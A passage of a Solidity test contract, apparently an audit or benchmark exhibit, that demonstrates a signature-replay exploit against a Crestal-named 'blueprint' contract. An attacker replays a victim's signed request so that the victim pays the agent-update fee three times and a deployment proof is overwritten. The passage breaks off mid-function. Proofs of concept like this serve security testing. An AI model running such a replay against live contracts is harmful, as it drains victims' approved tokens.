// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L05_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    bytes32 internal reqId;
    bytes internal sig;

    string internal constant CONFIG = "config-v1";
    string internal constant SERVER = "app.crestal.network";
    uint256 internal constant COST = 1e18;

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);

        _setup();
        _register();
        _createAgent();
        _firstUpdate();
        _workerProof("proof-1");
        _replayAndCheck();
        _workerProof("proof-2");
        _replayAndCheck();

        assertEq(_status(), 2, "final status not Pickup");
        assertEq(blueprint.getDeploymentProof(reqId), "proof-2", "proof not overwritten");
        assertEq(mockToken.balanceOf(alice), 1000e18 - 3 * COST, "unexpected victim balance");
        assertEq(
            mockToken.allowance(alice, address(blueprint)),
            type(uint256).max - 3 * COST,
            "allowance not consumed"
        );
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _register() private {
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
       